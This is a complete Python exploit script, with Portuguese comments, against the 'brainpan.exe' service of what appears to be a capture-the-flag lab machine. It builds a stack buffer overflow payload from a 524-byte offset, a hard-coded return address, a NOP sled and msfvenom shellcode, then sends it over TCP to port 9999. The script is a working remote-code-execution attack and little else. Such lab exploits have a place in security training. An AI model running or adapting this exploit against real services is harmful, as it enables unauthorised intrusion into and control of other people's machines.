#!/usr/bin/env python3
"""Envia o payload de overflow ao serviço brainpan.exe do laboratório."""

import argparse
import socket
import struct
from pathlib import Path


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="IP da Lab Machine")
    parser.add_argument("shellcode", type=Path, help="arquivo binário do msfvenom")
    parser.add_argument("--port", type=int, default=9999)
    parser.add_argument("--offset", type=int, default=524)
    parser.add_argument("--return-address", type=lambda value: int(value, 0), default=0x311712F3)
    args = parser.parse_args()

    shellcode = args.shellcode.read_bytes()
    if b"\x00" in shellcode:
        parser.error("o shellcode contém byte nulo e será truncado por strcpy")
    payload = (
        b"A" * args.offset
        + struct.pack("<I", args.return_address)
        + b"\x90" * 32
        + shellcode
    )
    print(f"Enviando {len(payload)} bytes para {args.target}:{args.port}")
    with socket.create_connection((args.target, args.port), timeout=6) as connection:
        connection.settimeout(3)
        try:
            print(connection.recv(4096).decode("latin-1", errors="replace"))
        except socket.timeout:
            pass
        connection.sendall(payload + b"\n")


if __name__ == "__main__":
    main()
